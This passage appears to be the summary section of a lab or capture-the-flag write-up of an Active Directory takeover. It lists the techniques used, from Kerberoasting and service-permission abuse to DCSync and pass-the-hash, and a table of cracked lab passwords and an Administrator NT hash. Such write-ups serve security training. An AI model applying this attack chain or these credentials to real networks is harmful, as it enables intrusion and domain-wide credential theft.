**Why:** A shell on the controller as the domain Administrator is the end of the chain, and it needs no password at all.

> **Tip:** DCSync needs the replication permission, not Domain Admin. Check every account you crack for replication rights before you assume the domain is out of reach.

---

## Key Techniques Used
- SMB / RDP / Kerberos (port 88) sweeps to identify domain members and locate the DC
- RID cycling to surface local accounts (`--rid-brute`) and `--local-auth` testing
- RDP foothold with clipboard + drive mapping
- Dual-homed host discovery (`ipconfig` vs local routing) and ligolo-ng pivoting (agent/proxy, named interface, route)
- LDAP user enumeration and spray-file building (users / pass / ips)
- Kerberoasting (netexec `--kerberoast`, Rubeus) with a clock-skew fix (`rdate`)
- Service object DACL abuse (`sc sdshow` / `convertfrom-sddlstring`, `sc config binpath=`) → SYSTEM
- SAM / LSA dumping and DCC2 (mscash2) cached-credential cracking
- DCSync via group-inherited replication rights (ITSync → GetChanges/GetChangesAll)
- Pass-the-hash to SMB and evil-winrm on the DC
- Operational hygiene (removing temporary admin membership)

## Credentials Collected

| Account | Password/Hash | Source |
|---------|--------------|--------|
| emiller | raymond1:P | Starting credentials |
| svc_web | oDr@gon13 | Kerberoast (TGS) → john |
| pprice | P@ssw0rd | CLIENT-2 LSA cached cred (mscash2) → john — member of ITSync (DCSync rights) |
| Administrator | NT `c0ced2de918b4a7c1b9f4efd225dd503` | DCSync (secretsdump) as pprice |
| krbtgt / all | NTLM hashes | DCSync (secretsdump) |
